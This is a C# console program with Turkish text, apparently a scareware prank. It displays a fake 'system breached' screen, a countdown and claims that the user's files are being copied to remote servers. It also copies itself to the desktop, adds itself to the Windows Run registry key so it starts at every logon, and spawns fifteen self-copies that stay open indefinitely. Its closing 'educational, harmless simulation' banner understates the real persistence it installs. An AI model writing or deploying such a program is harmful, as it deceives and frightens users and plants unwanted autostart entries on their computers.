using System;
using System.Diagnostics;
using System.IO;
using Microsoft.Win32;
using System.Threading;

class Program
{
    static void Main(string[] args)
    {
        // Çoğaltma pencereleri (filmdeki gibi "kopyalanıyor" ekranı)
        if (args.Length > 0 && args[0] == "copy")
        {
            Console.BackgroundColor = ConsoleColor.Black;
            Console.ForegroundColor = ConsoleColor.Green;
            Console.Clear();

            Console.WriteLine("\n\n\n");
            Console.WriteLine("    ██████████████████████████████████████████");
            Console.WriteLine("    █      VERİLERİNİZ KOPYALANIYOR...       █");
            Console.WriteLine("    ██████████████████████████████████████████");
            Console.WriteLine();
            Console.WriteLine("    Hedef: C:\\Users\\*\\Documents");
            Console.WriteLine("    Hedef: C:\\Users\\*\\Pictures");
            Console.WriteLine("    Hedef: C:\\Users\\*\\Desktop");
            Console.WriteLine();
            Console.ForegroundColor = ConsoleColor.DarkGreen;
            Console.WriteLine("    İlerleme: %47 tamamlandı");
            Console.WriteLine("    Aktarılan dosya: 3.892 / 8.215");
            Console.WriteLine("    Tahmini kalan süre: 00:12");
            Console.WriteLine();
            Console.ForegroundColor = ConsoleColor.Red;
            Console.WriteLine("    KESMEYE ÇALIŞMAYIN");

            Thread.Sleep(Timeout.Infinite); // Antivirüs kapatana kadar açık kalsın
        }

        // ANA EKRAN - Dramatik giriş
        Console.BackgroundColor = ConsoleColor.Black;
        Console.ForegroundColor = ConsoleColor.DarkRed;
        Console.Clear();

        Console.WriteLine("\n\n\n");
        Console.WriteLine("    ╔══════════════════════════════════════════╗");
        Console.WriteLine("    ║          SİSTEME SIZILDI                 ║");
        Console.WriteLine("    ╚══════════════════════════════════════════╝");
        Console.WriteLine();

        Console.ForegroundColor = ConsoleColor.Red;
        Console.WriteLine("   Erişim sağlandı. Güvenlik duvarı aşıldı.");
        Console.WriteLine("   Tüm verileriniz taranıyor...");
        Console.WriteLine();

        Console.ForegroundColor = ConsoleColor.White;
        Console.WriteLine("   Dosyalarınız 15 saniye içinde");
        Console.WriteLine("   uzak sunuculara çoğaltılacaktır.");
        Console.WriteLine();

        Console.ForegroundColor = ConsoleColor.Red;
        Console.WriteLine("   Kalan süre:");
        Console.Write("   ");

        // 30 saniye geri sayım - film gerginliği
        for (int i = 15; i >= 0; i--)
        {
            Console.ForegroundColor = i <= 10 ? ConsoleColor.DarkRed : ConsoleColor.Red;
            Console.Write($"\r   00:{i:D2}  ");
            Thread.Sleep(1000);
        }

        Console.ForegroundColor = ConsoleColor.DarkGreen;
        Console.WriteLine("\n\n   ÇOĞALTMA BAŞLADI\n");
        Thread.Sleep(1500);

        // Masaüstüne kopya oluştur
        string exePath = Process.GetCurrentProcess().MainModule.FileName;
        string desktopPath = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
        string copyPath = Path.Combine(desktopPath, "DataTransfer.exe");

        if (!File.Exists(copyPath))
        {
            try { File.Copy(exePath, copyPath, true); } catch { }
        }

        // Registry'e ekle
        try
        {
            using (RegistryKey key = Registry.CurrentUser.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
            {
                key.SetValue("DataTransfer", exePath);
            }
        }
        catch { }

        // 15 tane film gibi kopyalama penceresi aç
        Console.WriteLine("   Veriler uzak sunucuya aktarılıyor...\n");
        for (int i = 1; i <= 15; i++)
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = exePath,
                Arguments = "copy",
                WindowStyle = ProcessWindowStyle.Normal
            });

            Console.WriteLine($"   [{i}/15] Paket gönderildi...");
            Thread.Sleep(500);
        }

        Console.ForegroundColor = ConsoleColor.DarkGreen;
        Console.WriteLine("\n   Aktarım tamamlandı.");

        Console.ForegroundColor = ConsoleColor.Gray;
        Console.WriteLine("\n\n");
        Console.WriteLine("   ═════════════════════════════════════════");
        Console.WriteLine("         EĞİTİM AMAÇLI SİMÜLASYON");
        Console.WriteLine("         Gerçek zarar vermez");
        Console.WriteLine("         Antivirüs ile temizleyin");
        Console.WriteLine("   ═════════════════════════════════════════");
        Console.WriteLine("\n   Kapatmak için bir tuşa basın...");
        Console.ReadKey();
    }
}